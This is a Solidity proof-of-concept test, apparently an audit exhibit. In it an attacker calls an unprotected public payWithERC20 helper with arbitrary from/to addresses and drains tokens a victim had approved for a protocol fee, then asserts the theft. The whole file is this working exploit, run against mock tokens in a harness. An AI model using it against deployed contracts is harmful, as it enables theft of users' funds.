// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_580_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        uint256 amount = 100e18;

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Realistic protocol setup: mockToken is an accepted payment token with a 100e18 cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), amount);

        // Victim funds their wallet and approves the protocol for the normal agent-creation fee.
        mockToken.mint(victim, amount);
        vm.prank(victim);
        mockToken.approve(address(blueprint), amount);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Unprotected public payment helper lets any caller choose arbitrary from/to.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(attacker) - attackerBefore, amount, "attacker did not drain victim");
        assertEq(victimBefore - mockToken.balanceOf(victim), amount, "victim did not lose funds");
    }
}
